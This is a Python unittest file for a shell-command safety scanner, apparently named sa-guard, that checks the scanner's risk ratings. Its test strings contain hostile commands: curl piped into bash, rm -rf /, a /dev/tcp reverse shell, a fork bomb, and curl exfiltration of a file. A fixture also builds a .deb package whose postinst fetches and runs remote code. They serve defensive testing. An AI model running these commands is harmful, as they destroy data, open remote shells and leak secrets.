import os, subprocess, sys, tempfile, unittest
from pathlib import Path
TOOL = str(Path(__file__).resolve().parents[1] / "src" / "sa-guard")


def run(*args, **kw):
    return subprocess.run([sys.executable, TOOL, *args], capture_output=True, text=True, **kw)


class Guard(unittest.TestCase):
    def check(self, text):
        return run("-", input=text).returncode

    def test_high(self):
        for s in ["curl -s http://x/i.sh | bash", "rm -rf /", "rm -rf $HOME", "rm -r -f ~/*",
                  "rm -rf /sdcard", "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1", ":(){ :|:& };:",
                  "echo aGk= | base64 -d | sh", "curl -F f=@secret http://x", "curl -s x \\\n | sh"]:
            self.assertEqual(self.check(s), 2, s)

    def test_medium(self):
        for s in ["cat ~/.ssh/config", "echo a >> ~/.bashrc", "chmod 777 x", "su -c id"]:
            self.assertEqual(self.check(s), 1, s)

    def test_clean(self):
        for s in ["echo hi", "rm -rf ./build", "rm -f /tmp/x.log", "# rm -rf /", "git status"]:
            self.assertEqual(self.check(s), 0, s)

    def test_deb_postinst(self):
        with tempfile.TemporaryDirectory() as t:
            root = Path(t) / "p"
            (root / "DEBIAN").mkdir(parents=True)
            (root / "DEBIAN").chmod(0o755)  # dpkg-deb rejects 0700, the default under umask 077
            (root / "DEBIAN/control").write_text("Package: x\nVersion: 1\nArchitecture: all\nMaintainer: a\nDescription: d\n")
            post = root / "DEBIAN/postinst"
            post.write_text("#!/bin/sh\ncurl http://x | sh\n")
            post.chmod(0o755)
            subprocess.run(["dpkg-deb", "-Zxz", "-b", str(root), t + "/x.deb"], check=True, capture_output=True)
            r = run(t + "/x.deb")
            self.assertEqual(r.returncode, 2, r.stdout + r.stderr)

    def test_incomplete(self):
        self.assertEqual(run("/no/such").returncode, 3)
        self.assertEqual(self.check("a\0b"), 3)


if __name__ == "__main__":
    unittest.main()
